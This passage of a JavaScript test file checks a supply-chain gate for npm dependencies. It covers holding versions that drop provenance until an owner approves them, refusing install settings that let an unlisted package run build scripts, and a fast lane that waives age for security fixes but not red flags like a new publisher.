    review: async (pin, previous, opts) => (seen.push(["review", opts.approvals]), { ok: true, reasons: [], flagged: [], approved: [] }),
    closure: async (pin, previous, opts) => (seen.push(["closure", opts.approvals]), { ok: false, reasons: ["held"], flagged: [{ pkg: "x@1.0.0", flags: [] }], lock: null }),
  });
  assert.deepEqual(seen, [["review", approvals], ["closure", approvals]]);
  assert.deepEqual(result.flagged, [{ pkg: "x@1.0.0", flags: [] }], "the closure's red flags reach the evaluator's report");
});

test("a device tool's dropped provenance is held until the owner approves that exact version", async () => {
  const tool = "rf-ptool";
  serve({ [tool]: { "1.0.0": { provenance: true }, "1.1.0": {} } });
  const review = (approvals) => reviewDeviceTool(`${tool}@1.1.0`, `${tool}@1.0.0`, { isKnownHost: () => false, now: NOW, approvals });
  const held = await review([]);
  assert.equal(held.ok, false);
  assert.deepEqual(held.reasons, ["red flag provenance-dropped (before: npm provenance on 1.0.0; now: no npm provenance); held for the owner's approval"]);
  assert.equal((await review([approval(`${tool}@1.0.0`, "provenance-dropped")])).ok, false, "another version's approval");
  assert.equal((await review([approval(`${tool}@1.1.0`, "new-publisher")])).ok, false, "another flag's approval");
  const ok = await review([approval(`${tool}@1.1.0`, "provenance-dropped")]);
  assert.equal(ok.ok, true, ok.reasons.join("; "));
  assert.deepEqual(ok.approved, [{ pkg: `${tool}@1.1.0`, flag: "provenance-dropped", reason: "checked the release notes" }]);
  // Approval clears the flag, never the age: a young version still waits (or takes the fast lane).
  serve({ "rf-ptool-young": { "1.0.0": { provenance: true }, "1.1.0": { hours: 2 } } });
  const young = await reviewDeviceTool("rf-ptool-young@1.1.0", "rf-ptool-young@1.0.0", { isKnownHost: () => false, now: NOW, approvals: [approval("rf-ptool-young@1.1.0", "provenance-dropped")] });
  assert.equal(young.ok, false);
  assert.match(young.reasons.join(), /under 24 hours ago/);
});

test("self-update reviews an evaluator's device tool locks with the owner's approvals as the verified tip has them", async () => {
  const tool = "rf-tiptool@1.0.0";
  const lock = (n) => lockEntry(`${JSON.stringify({ n })}\n`);
  const before = { ...PIN("v0.1.8-nightly.20261109.4399", "old"), deviceTools: [tool], deviceToolLocks: { [tool]: lock(1) } };
  const after = { ...PIN("v0.1.9-nightly.20261110.4478", "next"), deviceTools: [tool], deviceToolLocks: { [tool]: lock(2) } };
  const files = approvalsFile(approval("rf-tiphelper@1.1.0", "new-publisher"));
  const seen = [];
  const problem = await reviewApprovals({
    short: "abc1234",
    before,
    after,
    moved: Object.entries(after.channels),
    snapshot: { show: (sha, file) => (file === DEVICE_TOOL_PINS ? JSON.stringify({ "rf-tiptool": "1.0.0" }) : null) },
    out: ([command, spec]) => (command === "show" && spec.startsWith("tip:") ? (files[spec.slice(4)] ?? null) : null),
    at: "tip",
    isKnownHost: () => false,
    reviewClosure: async (pin, previous, opts) => (seen.push(opts.approvals), { ok: true, reasons: [], notes: [], lock: opts.lock }),
    advisories: async () => [],
    now: NOW,
    report: () => {},
  });
  assert.equal(problem, null);
  assert.deepEqual(seen, [[approval("rf-tiphelper@1.1.0", "new-publisher")]], "the relocked closure was reviewed with them");
});

test("the staged install refuses an allowBuilds that lets a package outside the desktop build's list run scripts, before anything runs", async () => {
  assert.deepEqual(widenedBuilds("allowBuilds:\n  esbuild: true\n  hidden-hook: false\n"), []);
  assert.deepEqual(widenedBuilds("packages: []\n"), []);
  assert.deepEqual(widenedBuilds("allowBuilds:\n  esbuild: true\n  hidden-hook: true\n"), ["hidden-hook"]);
  assert.deepEqual(widenedBuilds('allowBuilds: {"hidden-hook": yes}\n'), ["hidden-hook"]);
  assert.deepEqual(widenedBuilds("allowBuilds: [hidden-hook]\n"), ["everything (allowBuilds isn't a map)"]);
  assert.match(widenedBuilds("allowBuilds: {\n")[0], /^everything \(its YAML can't be read/);
  const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "t3b-rf-stage-")));
  try {
    const stage = path.join(root, "app");
    fs.mkdirSync(stage);
    fs.writeFileSync(path.join(stage, "package.json"), JSON.stringify({ name: "stage", private: true, dependencies: { "hidden-hook": "1.1.0" } }));
    fs.writeFileSync(path.join(stage, "pnpm-workspace.yaml"), "allowBuilds:\n  esbuild: true\n  hidden-hook: true\n");
    // A stand-in pnpm that would leave a mark if anything ran it.
    const marker = path.join(root, "RAN");
    const pnpm = path.join(root, "pnpm");
    fs.writeFileSync(pnpm, `#!/bin/sh\ntouch '${marker}'\n`, { mode: 0o755 });
    const env = { PATH: process.env.PATH, BLACKSAND_T3_STAGE_ROOT: root, BLACKSAND_T3_VERIFIED_LOCK: path.join(root, "none.yaml"), BLACKSAND_T3_STAGE_RECORD: path.join(root, "records.jsonl"), BLACKSAND_T3_SHIM_DIR: path.join(root, "shims") };
    await assert.rejects(guardedInstall(stage, env, { installer: () => pnpm }), /lets hidden-hook run install scripts, outside the desktop build's/);
    assert.equal(fs.existsSync(marker), false);
    assert.equal(fs.existsSync(path.join(stage, "node_modules")), false);
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------- fast lane --

test("the fast lane still waives the age of a security fix, never a red flag, and measures its baseline at 24 hours", async () => {
  serve({
    "rf-lane": { "1.0.0": { hours: 30 }, "1.0.1": { hours: 2 } },
    "rf-lane-new": { "1.0.0": { hours: 30 }, "1.0.1": { hours: 2, user: "mallory" } },
    "rf-lane-fresh": { "1.0.0": { hours: 20 }, "1.0.1": { hours: 2 } },
  });
  const waive = async (pkg) => (pkg.endsWith("@1.0.1") ? "fixes GHSA-test" : null);
  const lane = await gate(lockOf("rf-lane@1.0.0"), lockOf("rf-lane@1.0.1"), { waive });
  assert.equal(lane.ok, true);
  assert.deepEqual(lane.waived.map((w) => w.pkg), ["rf-lane@1.0.1"]);
  const flagged = await gate(lockOf("rf-lane-new@1.0.0"), lockOf("rf-lane-new@1.0.1"), { waive });
  assert.equal(flagged.ok, false);
  assert.deepEqual(flagged.waived.map((w) => w.pkg), ["rf-lane-new@1.0.1"], "its age is waived");
  assert.deepEqual(flagsOf(flagged), [["rf-lane-new@1.0.1", ["new-publisher"]]], "its red flag isn't");
  // Continuity's baseline: a version 30 hours old counts at the 24-hour minimum; one 20 hours old doesn't.
  assert.equal((await publisherContinuity("rf-lane", "1.0.1", { accepted: ["1.0.0"], now: NOW })).ok, true);
  assert.equal((await publisherContinuity("rf-lane-fresh", "1.0.1", { accepted: ["1.0.0"], now: NOW })).code, "no-aged-baseline");
  // The lane itself is unchanged: a curated fix of an open advisory, from the usual publisher.
  const open = [{ id: "GHSA-aaaa-bbbb-cccc", aliases: [], packages: [{ pkg: "rf-lane@1.0.0", fixed: ["1.0.1"] }] }];
  const made = makeFastLane({ basePackages: ["rf-lane@1.0.0"], openAdvisories: open, now: NOW, advisories: async () => [] });
  assert.match(await made("rf-lane@1.0.1"), /^fixes GHSA-aaaa-bbbb-cccc \(publisher alice/);
});
